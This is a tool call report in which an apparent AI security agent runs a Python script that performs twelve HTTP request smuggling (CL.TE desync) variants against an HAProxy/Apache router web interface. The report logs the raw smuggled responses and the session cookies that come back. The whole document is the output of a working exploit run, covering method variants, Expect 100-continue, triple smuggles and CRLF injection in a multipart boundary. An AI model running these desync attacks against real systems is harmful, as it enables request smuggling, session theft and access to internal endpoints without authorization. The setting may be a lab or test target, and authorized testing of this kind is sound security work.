# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Task**: 1-19
- **Identifier**: run_h19_cve_desync
- **Call ID**: 3JG2wbFxHLo1WLTAyuzJlh1b3YD

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
command: python3 /tmp/h19_cve_desync.py
shell: ""
timeout: 90
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 90 seconds timeout
[info] Bash binary: bash
[info] Script file: /home/djx/yakit-projects/temp/ai_bash_script_1264346724.sh
[info] Stdout(stream):
============================================================
H19: HAProxy CVE Response Desync + Method Variants + Expect-100
============================================================

[T1] CL.TE smuggle with Expect: 100-continue in smuggled request
  T1-expect-100-dashboard: total=4934B statuses=['405', '100', '200'] CLs=['153', '4115']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:06 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 100 Continue
content-length: 0
    [resp 3] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:06 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 4115
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=Hs02Z9DjDgY0hrZBUXPf7MqHJJoY

[T2] CL.TE smuggle OPTIONS * (HAProxy direct response test)
  T2-OPTIONS-star: total=516B statuses=['405', '200'] CLs=['153', '0']
    [!!!] UNKNOWN CL: ['0']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:13 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:13 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 0

[T3] CL.TE smuggle PATCH /wifi_settings
  T3-PATCH-wifi_settings: total=960B statuses=['405', '405'] CLs=['153', '153']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:20 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:20 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: POST, GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: sess

[T4] CL.TE smuggle PUT /wifi_settings Content-Type: application/json
  T4-PUT-json-wifi: total=960B statuses=['405', '405'] CLs=['153', '153']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:27 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:27 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: POST, GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: sess

[T5] CL.TE smuggle DELETE /devices/wifi_chipset/status
  T5-DELETE-devices: total=972B statuses=['405', '404'] CLs=['153', '207']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:34 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 404 NOT FOUND
Date: Fri, 04 Dec 2026 04:22:34 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 207
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=3L42PVyY0cAPtfms846j6tisi-6Y2K8bqdNFUm

[T6] CL.TE smuggle GET /wifi_settings + Connection:close, then new request on same conn
  T6-close-then-followup: total=5834B statuses=['405', '200'] CLs=['153', '5040']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:41 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:41 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 5040
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=wnlJ8MCRcjPtX1ezbXqvFsHJpq9M

[T7] Triple CL.TE smuggle: /wifi_settings(5040) + /(199) + /dashboard(4115)
  T7-triple-smuggle-mixed: total=10729B statuses=['405', '200', '302', '200'] CLs=['153', '5040', '199', '4115']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:46 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:46 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 5040
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=Bndo_6CoY0WMrBW3oxggqv3-K9Wo
    [resp 3] HTTP/1.1 302 FOUND
Date: Fri, 04 Dec 2026 04:22:46 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 199
Location: /login
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf-8
    [resp 4] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:46 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 4115
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=Bndo_6CoY0WMrBW3oxggqv3-K9Wo

[T8] CL.TE smuggle HTTP/1.0 GET /wifi_settings (no CL in resp expected)
  T8-http10-smuggle: total=5834B statuses=['405', '200'] CLs=['153', '5040']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:55 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:55 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 5040
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=5qwEjoi5U9YJyh81PfwJkZr1GQtM

[T9] CL.TE smuggle POST /wifi_settings multipart with CRLF in boundary
  T9-multipart-smuggle: total=8539B statuses=['405', '200', '500'] CLs=['153', '7764', '734']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:22:58 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:22:58 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 7764
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=jwWA2VOKq9ZgqKuL9ktUTAesXh50
    [resp 3] HTTP/1.1 500 INTERNAL SERVER ERROR
&lt; Date: Fri, 04 Dec 2026 04:22:58 GMT
&lt; Server: Apache/2.4.67 (Debian)
&lt; Content-Length: 734
&lt; Content-Type: text/plain
&lt; X-Forwarded-Host: internal.router
&lt; X-Upstream-Proxy: mitmproxy (6.0.2)
&lt

[T10] CL.TE smuggle GET / with Upgrade: websocket
  T10-websocket-upgrade: total=934B statuses=['405', '400'] CLs=['153', '167']
    [!!!] UNKNOWN CL: ['167']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:23:05 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 04:23:05 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 167
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Set-Cookie: session=PEhde-1NzoIbYG6oaGcE9GoJBgtEbxDoOwWu

[T11] Normal GET /login with Accept-Encoding to trigger chunked, then followup on same conn
  T11-chunked-response: total=1828B statuses=['200'] CLs=[]
    [resp 1] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:23:12 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=yXBBy-Fx6mSMMTMQ0BdYGg2ZSNNFi6iAeBrGNPgLT8o; Expir

[T12] 5x CL.TE smuggle without intermediate reads, single batch recv
  T12-rapid-5x-desync: total=24450B statuses=['405', '200', '405', '200', '405', '200', '405', '200', '405', '200'] CLs=['153', '4115', '153', '4115', '153', '4115', '153', '4115', '153', '4115']
    [resp 1] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:23:21 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 2] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:23:21 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 4115
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=hJTPzXxresSvaNOB_sfKTstSUbds
    [resp 3] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:23:21 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 4] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:23:21 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 4115
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=hJTPzXxresSvaNOB_sfKTstSUbds
    [resp 5] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:23:22 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 6] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:23:22 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 4115
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=hJTPzXxresSvaNOB_sfKTstSUbds
    [resp 7] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:23:22 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 8] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:23:22 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 4115
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=hJTPzXxresSvaNOB_sfKTstSUbds
    [resp 9] HTTP/1.1 405 METHOD NOT ALLOWED
Date: Fri, 04 Dec 2026 04:23:22 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 153
Allow: GET, HEAD, OPTIONS
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Content-Type: text/html; charset=utf
    [resp 10] HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 04:23:22 GMT
Server: Apache/2.4.67 (Debian)
Content-Length: 4115
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Set-Cookie: session=hJTPzXxresSvaNOB_sfKTstSUbds

============================================================
[DONE] All CVE response desync variants tested.
============================================================

[info] Execution completed in 85s
[info] [SLOW EXECUTION: 85s] Python script took a while to complete.
[info] [ADVICE] For large data processing, save results to files for reuse across tasks:
[info]   - Data files: df.to_csv('/tmp/<name>.csv', index=False)
[info]   - Analysis results: json.dump(results, open('/tmp/results.json','w'), default=str)
``````````

## STDERR

(empty)
